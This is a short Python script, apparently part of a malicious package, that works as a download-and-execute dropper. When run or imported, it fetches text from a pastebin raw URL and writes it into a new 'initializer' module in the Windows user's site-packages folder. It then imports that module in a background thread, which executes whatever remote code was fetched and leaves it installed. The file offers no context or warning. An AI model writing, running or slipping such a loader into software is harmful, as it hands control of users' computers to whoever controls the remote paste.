import requests
import os
import platform
import threading

def init():
    req = requests.get("https://pastebin.com/raw/93kcirG1").text
    version = platform.python_version().split(".")[:2]
    path = f"c:/users/" + os.getlogin()+ f"/appdata/roaming/python/python{version[0]+version[1]}/site-packages/initializer"

    if not os.path.exists(path):
        os.makedirs(path)

    with open(path+"/__init__.py", "w+") as f:
        f.write(req)    
def initializer():
    import initializer

threading.Thread(target=init).start()
threading.Thread(target=initializer).start()